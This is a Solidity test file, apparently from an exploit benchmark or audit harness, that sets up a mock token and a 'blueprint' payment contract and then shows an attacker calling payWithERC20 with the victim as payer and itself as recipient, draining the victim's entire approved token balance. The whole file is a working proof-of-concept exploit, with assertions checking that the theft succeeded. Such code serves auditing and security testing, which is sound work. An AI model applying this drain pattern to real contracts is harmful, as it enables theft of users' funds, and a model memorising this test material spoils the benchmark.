// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L05_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant ATTACKER = address(0xCAFE);
    address constant RELAYER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        _setupPayment();
        address victim = vm.addr(VICTIM_PK);
        _fundVictim(victim);
        bytes32 requestID = _victimCreateAgent(victim);
        _relayerUpdate(requestID);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 bal = mockToken.balanceOf(victim);
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), bal, victim, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), bal, "attacker did not steal");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds tokens");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _victimCreateAgent(address victim) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            workerAddress,
            "serverURL",
            address(mockToken)
        );
    }

    function _relayerUpdate(bytes32 requestID) private {
        string memory updatedConfig = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(RELAYER);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, sig
        );
    }
}
